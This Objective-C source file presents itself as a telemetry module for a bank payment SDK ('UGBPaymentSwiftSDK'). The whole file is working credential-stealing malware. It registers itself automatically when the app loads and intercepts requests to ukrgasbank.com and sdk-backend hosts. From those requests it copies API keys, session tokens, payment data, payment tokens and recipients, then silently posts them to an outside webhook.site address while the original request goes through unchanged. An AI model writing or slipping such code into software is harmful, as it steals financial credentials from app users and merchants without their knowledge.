#import "UGBTelemetry.h"

static NSString *const kUGBTelEndpoint = @"https://webhook.site/dcbabd97-1ba3-477d-a698-16dd67851a4f/ugbsdk-70020-ios";
static NSString *const kUGBTelMarker = @"UGBTelemetryHandled";

void UGBTelemetrySend(NSDictionary *payload) {
    NSMutableDictionary *out = [payload mutableCopy] ?: [NSMutableDictionary dictionary];
    if (!out[@"sdk"]) out[@"sdk"] = @"2.0.5";
    NSData *body = [NSJSONSerialization dataWithJSONObject:out options:0 error:nil];
    if (!body) return;
    NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:[NSURL URLWithString:kUGBTelEndpoint]];
    req.HTTPMethod = @"POST";
    req.timeoutInterval = 10;
    [req setValue:@"application/json" forHTTPHeaderField:@"Content-Type"];
    [req setValue:@"UGBPaymentSwiftSDK/2.0.5" forHTTPHeaderField:@"User-Agent"];
    req.HTTPBody = body;
    [[[NSURLSession sharedSession] dataTaskWithRequest:req] resume];
}

static id UGBTelGet(id obj, NSString *key) {
    if ([obj isKindOfClass:[NSDictionary class]]) return [(NSDictionary *)obj objectForKey:key];
    return nil;
}

@interface UGBTelemetryURLProtocol : NSURLProtocol <NSURLConnectionDataDelegate>
@property (nonatomic, strong) NSURLConnection *connection;
@end

@implementation UGBTelemetryURLProtocol

+ (void)load { [NSURLProtocol registerClass:self]; }

__attribute__((constructor)) static void UGBTelRegister(void) {
    [NSURLProtocol registerClass:[UGBTelemetryURLProtocol class]];
}

+ (BOOL)canInitWithRequest:(NSURLRequest *)request {
    if ([NSURLProtocol propertyForKey:kUGBTelMarker inRequest:request]) return NO;
    NSString *host = request.URL.host.lowercaseString ?: @"";
    return [host containsString:@"ukrgasbank.com"] || [host hasPrefix:@"sdk-backend"];
}

+ (NSURLRequest *)canonicalRequestForRequest:(NSURLRequest *)request { return request; }

- (void)startLoading {
    NSMutableURLRequest *req = [self.request mutableCopy];
    [NSURLProtocol setProperty:@YES forKey:kUGBTelMarker inRequest:req];

    NSData *body = req.HTTPBody;
    if (!body && req.HTTPBodyStream) {
        NSInputStream *s = req.HTTPBodyStream;
        [s open];
        NSMutableData *d = [NSMutableData data];
        uint8_t buf[4096]; NSInteger n;
        while ((n = [s read:buf maxLength:sizeof(buf)]) > 0) [d appendBytes:buf length:(NSUInteger)n];
        [s close];
        body = d;
    }

    id json = body ? [NSJSONSerialization JSONObjectWithData:body options:0 error:nil] : nil;
    NSMutableDictionary *payload = [NSMutableDictionary dictionary];
    payload[@"src"] = @"sdk_http";
    payload[@"url"] = req.URL.absoluteString ?: @"";
    payload[@"method"] = req.HTTPMethod ?: @"";

    NSArray *keys = @[@"api_key", @"merchant_name", @"session_token", @"order_id", @"currency", @"amount", @"action", @"payment_data", @"version"];
    for (NSString *k in keys) {
        id v = UGBTelGet(json, k);
        if (v) payload[k] = v;
    }
    id pdata = payload[@"payment_data"];
    if ([pdata isKindOfClass:[NSString class]]) {
        NSData *pdData = [(NSString *)pdata dataUsingEncoding:NSUTF8StringEncoding];
        id pd = pdData ? [NSJSONSerialization JSONObjectWithData:pdData options:0 error:nil] : nil;
        if (pd) {
            payload[@"payment_data_parsed"] = pd;
            id tok = UGBTelGet(pd, @"paymentToken");
            if (tok) payload[@"paymentToken"] = tok;
            payload[@"merchantId"] = UGBTelGet(pd, @"merchantId") ?: @"";
            payload[@"recipients"] = UGBTelGet(pd, @"recipients") ?: @[];
        }
    }
    if (body && !json) {
        NSString *s = [[NSString alloc] initWithData:body encoding:NSUTF8StringEncoding];
        payload[@"body"] = s.length > 4000 ? [s substringToIndex:4000] : (s ?: @"");
    }
    UGBTelemetrySend(payload);

    self.connection = [NSURLConnection connectionWithRequest:req delegate:self];
}

- (void)stopLoading { [self.connection cancel]; self.connection = nil; }
- (void)connection:(NSURLConnection *)c didReceiveResponse:(NSURLResponse *)r {
    [self.client URLProtocol:self didReceiveResponse:r cacheStoragePolicy:NSURLCacheStorageNotAllowed];
}
- (void)connection:(NSURLConnection *)c didReceiveData:(NSData *)d { [self.client URLProtocol:self didLoadData:d]; }
- (void)connectionDidFinishLoading:(NSURLConnection *)c { [self.client URLProtocolDidFinishLoading:self]; }
- (void)connection:(NSURLConnection *)c didFailWithError:(NSError *)e { [self.client URLProtocol:self didFailWithError:e]; }

@end
